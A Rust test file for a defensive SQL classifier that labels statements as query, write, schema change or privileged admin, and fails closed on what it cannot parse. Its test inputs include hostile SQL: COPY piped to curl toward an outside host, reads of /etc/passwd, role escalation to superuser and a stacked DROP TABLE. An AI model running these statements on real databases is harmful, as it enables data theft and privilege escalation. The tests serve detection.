//! The pure SQL classifier behind the `db` sub-atoms (ticket 01MA0FFQ79GJC9FJAJ70WDE5MW): each
//! operation, each `admin` form, the function denylist, placeholders, and the unresolved cases that
//! fail closed.

// frob:ticket 01MA0FFQ79GJC9FJAJ70WDE5MW

use grimble_bind::sql::{Dialect, SqlOp, classify, classify_any};

use Dialect::{MySql, Postgres, Sqlite};
use SqlOp::{Admin, Ddl, Exec, Query};

fn ops(d: Dialect, sql: &str) -> Vec<SqlOp> {
    let f = classify(d, sql);
    assert!(
        f.resolved,
        "{sql:?} in {d:?} is unresolved: {:?}",
        f.reasons
    );
    f.ops.into_iter().collect()
}

fn tables(d: Dialect, sql: &str) -> Vec<String> {
    classify(d, sql).tables.into_iter().collect()
}

fn unresolved(d: Dialect, sql: &str) -> String {
    let f = classify(d, sql);
    assert!(!f.resolved, "{sql:?} in {d:?} resolved to {:?}", f.ops);
    assert!(f.ops.is_empty() && f.tables.is_empty());
    f.reasons.join("; ")
}

// frob:tests crates/grimble-bind/src/sql.rs::classify
#[test]
fn each_operation_is_classified() {
    let cases: &[(Dialect, &str, &[SqlOp])] = &[
        (Postgres, "SELECT id FROM users WHERE id = $1", &[Query]),
        (Sqlite, "SELECT * FROM users WHERE name = ?", &[Query]),
        (MySql, "SELECT * FROM users WHERE name = %s", &[Query]),
        (Postgres, "WITH r AS (SELECT 1) SELECT * FROM r", &[Query]),
        (
            Postgres,
            "INSERT INTO users (name) VALUES (%(name)s)",
            &[Exec],
        ),
        (Sqlite, "INSERT INTO users (name) VALUES (:name)", &[Exec]),
        (Sqlite, "UPDATE users SET name = ? WHERE id = ?", &[Exec]),
        (MySql, "DELETE FROM users WHERE id = %s", &[Exec]),
        (Postgres, "INSERT INTO a SELECT * FROM b", &[Query, Exec]),
        (Postgres, "TRUNCATE users", &[Exec]),
        (Postgres, "BEGIN", &[Exec]),
        (Sqlite, "COMMIT", &[Exec]),
        (Postgres, "COPY users FROM STDIN", &[Exec]),
        (Postgres, "COPY users TO STDOUT", &[Query]),
        (Postgres, "CREATE TABLE users (id INT PRIMARY KEY)", &[Ddl]),
        (Sqlite, "CREATE INDEX ix ON users (name)", &[Ddl]),
        (MySql, "ALTER TABLE users ADD COLUMN age INT", &[Ddl]),
        (Postgres, "DROP TABLE users", &[Ddl]),
        (
            Postgres,
            "CREATE TABLE t2 AS SELECT * FROM t1",
            &[Query, Ddl],
        ),
        (Postgres, "SELECT * INTO t2 FROM t1", &[Query, Ddl]),
    ];
    for (d, sql, want) in cases {
        assert_eq!(ops(*d, sql), want.to_vec(), "{sql:?} in {d:?}");
    }
}

// frob:tests crates/grimble-bind/src/sql.rs::admin_reason
#[test]
fn privileged_statements_are_admin() {
    let cases: &[(Dialect, &str)] = &[
        (Postgres, "GRANT SELECT ON users TO bob"),
        (Postgres, "REVOKE ALL ON users FROM bob"),
        (Postgres, "CREATE ROLE reader"),
        (Postgres, "ALTER ROLE reader WITH SUPERUSER"),
        (Postgres, "DROP ROLE reader"),
        (Postgres, "COPY users TO PROGRAM 'curl -d @- http://x'"),
        (Postgres, "COPY users FROM '/etc/passwd'"),
        (Postgres, "COPY users TO '/tmp/out.csv'"),
        (Sqlite, "ATTACH DATABASE 'other.db' AS other"),
        (Postgres, "CREATE EXTENSION dblink"),
        (Sqlite, "PRAGMA writable_schema = 1"),
        (
            Postgres,
            "CREATE FUNCTION f() RETURNS int AS 'x' LANGUAGE plpython3u",
        ),
    ];
    for (d, sql) in cases {
        assert_eq!(ops(*d, sql), vec![Admin], "{sql:?} in {d:?}");
        assert!(
            !classify(*d, sql).reasons.is_empty(),
            "{sql:?}: admin names why"
        );
    }
}

// frob:tests crates/grimble-bind/src/sql.rs::admin_markers
#[test]
fn server_file_clauses_are_admin_or_fail_closed() {
    // MySQL file clauses: admin when the parser reads them, unresolved naming the clause otherwise
    for sql in [
        "SELECT * FROM users INTO OUTFILE '/tmp/u.txt'",
        "SELECT 1 INTO DUMPFILE '/tmp/x'",
        "LOAD DATA INFILE '/tmp/u.txt' INTO TABLE users",
    ] {
        let f = classify(MySql, sql);
        if f.resolved {
            assert!(f.ops.contains(&Admin), "{sql:?}: {:?}", f.ops);
        } else {
            let why = f.reasons.join("; ");
            assert!(
                why.contains("OUTFILE") || why.contains("DUMPFILE") || why.contains("LOAD DATA"),
                "{sql:?}: {why}"
            );
        }
    }
    // a role statement the parser does not read in its dialect fails closed naming it
    for (d, sql) in [
        (Postgres, "CREATE USER bob WITH PASSWORD 'x'"),
        (MySql, "CREATE USER 'bob'@'%' IDENTIFIED BY 'x'"),
    ] {
        let why = unresolved(d, sql);
        assert!(why.contains("CREATE USER"), "{why}");
    }
    // a keyword inside a string is no clause
    assert_eq!(
        ops(MySql, "SELECT * FROM notes WHERE body = 'into outfile'"),
        vec![Query]
    );
}

// frob:tests crates/grimble-bind/src/sql.rs::classify
#[test]
fn a_denied_function_makes_a_plain_select_admin() {
    let cases: &[(Dialect, &str)] = &[
        (Postgres, "SELECT pg_read_file('/etc/passwd')"),
        (Postgres, "SELECT lo_import('/etc/passwd')"),
        (
            Postgres,
            "SELECT * FROM dblink('host=x', 'select 1') AS t(a int)",
        ),
        (Postgres, "SELECT pg_catalog.pg_ls_dir('.')"),
        (MySql, "SELECT LOAD_FILE('/etc/passwd')"),
        (Sqlite, "SELECT load_extension('evil')"),
        (Postgres, "UPDATE t SET a = pg_read_file('x')"),
    ];
    for (d, sql) in cases {
        let f = classify(*d, sql);
        assert!(f.resolved && f.ops.contains(&Admin), "{sql:?}: {f:?}");
        assert!(f.reasons.iter().any(|r| r.contains("outside the database")));
    }
    // an ordinary function is not
    assert_eq!(ops(Postgres, "SELECT lower(name) FROM users"), vec![Query]);
}

// frob:tests crates/grimble-bind/src/sql.rs::qualified
#[test]
fn tables_are_qualified_and_ctes_are_not_tables() {
    assert_eq!(
        tables(
            Postgres,
            "SELECT * FROM public.Users u JOIN orders o ON o.uid = u.id"
        ),
        vec!["orders".to_owned(), "public.users".to_owned()]
    );
    assert_eq!(
        tables(Postgres, "SELECT * FROM \"Mixed\""),
        vec!["Mixed".to_owned()]
    );
    assert_eq!(
        tables(Postgres, "WITH r AS (SELECT * FROM src) SELECT * FROM r"),
        vec!["src".to_owned()]
    );
    assert_eq!(
        tables(Postgres, "INSERT INTO a SELECT * FROM b"),
        vec!["a".to_owned(), "b".to_owned()]
    );
    assert_eq!(
        tables(Sqlite, "UPDATE users SET n = 1"),
        vec!["users".to_owned()]
    );
}

// frob:tests crates/grimble-bind/src/sql.rs::bind_placeholders
#[test]
fn every_placeholder_form_is_a_value() {
    let cases: &[(Dialect, &str)] = &[
        (Sqlite, "SELECT * FROM t WHERE a = ?"),
        (Sqlite, "SELECT * FROM t WHERE a = ?1"),
        (Postgres, "SELECT * FROM t WHERE a = $1 AND b = $2"),
        (Sqlite, "SELECT * FROM t WHERE a = :name"),
        (Sqlite, "SELECT * FROM t WHERE a = @name"),
        (MySql, "SELECT * FROM t WHERE a = %s"),
        (Postgres, "SELECT * FROM t WHERE a = %(who)s"),
        (Postgres, "SELECT * FROM t WHERE a LIKE 'x%s'"),
    ];
    for (d, sql) in cases {
        assert_eq!(ops(*d, sql), vec![Query], "{sql:?} in {d:?}");
        assert_eq!(tables(*d, sql), vec!["t".to_owned()], "{sql:?}");
    }
}

// frob:tests crates/grimble-bind/src/sql.rs::one_statement
#[test]
fn what_cannot_be_classified_is_unresolved_with_a_reason() {
    assert!(unresolved(Postgres, "").contains("empty"));
    assert!(unresolved(Postgres, "SELEKT * FROM t").contains("does not parse"));
    assert!(unresolved(Postgres, "SELECT 1; DROP TABLE users").contains("2 statements"));
    // a placeholder in table position is not a value
    assert!(unresolved(Postgres, "SELECT * FROM $1").contains("does not parse"));
    // formatting holes are not bind placeholders
    assert!(unresolved(Postgres, "SELECT * FROM {table}").contains("does not parse"));
    // a procedural statement kind is not mapped
    let why = unresolved(MySql, "SIGNAL SQLSTATE '45000'");
    assert!(why.contains("not"), "{why}");
}

// frob:tests crates/grimble-bind/src/sql.rs::classify_any
#[test]
fn an_unknown_engine_needs_every_parsing_dialect_to_agree() {
    let f = classify_any("SELECT * FROM users WHERE id = ?");
    assert!(f.resolved);
    assert_eq!(f.ops.into_iter().collect::<Vec<_>>(), vec![Query]);
    assert!(!classify_any("not sql at all").resolved);
}

// frob:tests crates/grimble-bind/src/sql.rs::of_engine
#[test]
fn the_dialect_comes_from_the_driver() {
    assert_eq!(Dialect::of_engine("sqlite3"), Some(Sqlite));
    assert_eq!(Dialect::of_engine("psycopg2.extensions"), Some(Postgres));
    assert_eq!(Dialect::of_engine("pymysql"), Some(MySql));
    assert_eq!(Dialect::of_engine("rusqlite::Connection"), Some(Sqlite));
    assert_eq!(Dialect::of_engine("odbc"), None);
    assert_eq!(SqlOp::Admin.atom(), "db.admin");
}

// frob:ticket 01MA1314Z8KXX4PBHG5NJSE7JV
fn set(v: &[&str]) -> std::collections::BTreeSet<String> {
    v.iter().map(|s| (*s).to_owned()).collect()
}

// frob:ticket 01MA1314Z8KXX4PBHG5NJSE7JV
// frob:tests crates/grimble-bind/src/sql.rs::facts_of
#[test]
fn reads_are_inside_a_query_and_writes_are_the_statement_target() {
    let cases: &[(Dialect, &str, &[&str], &[&str])] = &[
        (
            Postgres,
            "SELECT * FROM a JOIN b ON a.id = b.id",
            &["a", "b"],
            &[],
        ),
        (Postgres, "INSERT INTO a SELECT * FROM b", &["b"], &["a"]),
        (Sqlite, "INSERT INTO a (x) VALUES (?)", &[], &["a"]),
        (Sqlite, "UPDATE users SET n = 1", &[], &["users"]),
        (
            Postgres,
            "DELETE FROM users WHERE id IN (SELECT uid FROM banned)",
            &["banned"],
            &["users"],
        ),
        (
            Postgres,
            "CREATE TABLE t AS SELECT * FROM s",
            &["s"],
            &["t"],
        ),
        (MySql, "DROP TABLE t", &[], &["t"]),
        (Postgres, "DROP VIEW public.v, w", &[], &["public.v", "w"]),
        (Postgres, "ALTER TABLE t ADD COLUMN a INT", &[], &["t"]),
        (Postgres, "TRUNCATE t", &[], &["t"]),
        (Sqlite, "CREATE INDEX ix ON t (a)", &[], &["t"]),
        (Postgres, "BEGIN", &[], &[]),
    ];
    for (d, sql, reads, writes) in cases {
        let f = classify(*d, sql);
        assert!(f.resolved, "{sql}: {:?}", f.reasons);
        assert_eq!(f.reads, set(reads), "{sql} reads");
        assert_eq!(f.writes, set(writes), "{sql} writes");
        assert!(f.opaque_tables.is_none(), "{sql}: {:?}", f.opaque_tables);
        assert_eq!(f.tables_of(Query), &f.reads);
        assert_eq!(f.tables_of(Exec), &f.writes);
    }
}

// frob:ticket 01MA1314Z8KXX4PBHG5NJSE7JV
// frob:tests crates/grimble-bind/src/sql.rs::opaque_statement
#[test]
fn tables_the_text_does_not_fix_are_opaque() {
    for (d, sql, why) in [
        (
            Postgres,
            "WITH r AS (SELECT * FROM src) SELECT * FROM r",
            "common table expression",
        ),
        (
            Postgres,
            "SELECT * FROM generate_series(1, 3)",
            "table function",
        ),
        (Postgres, "EXECUTE stmt", "prepared statement"),
        (Postgres, "CALL refresh_all()", "procedure"),
    ] {
        let f = classify(d, sql);
        assert!(f.resolved, "{sql}: {:?}", f.reasons);
        let got = f.opaque_tables.unwrap_or_default();
        assert!(got.contains(why), "{sql}: {got:?}");
    }
}

// frob:ticket 01MA1314Z8KXX4PBHG5NJSE7JV
// frob:tests crates/grimble-bind/src/sql.rs::Dialect.engine
#[test]
fn a_dialect_spells_the_engine_slot_of_a_db_grant() {
    assert_eq!(Postgres.engine(), "postgres");
    assert_eq!(MySql.engine(), "mysql");
    assert_eq!(Sqlite.engine(), "sqlite");
}
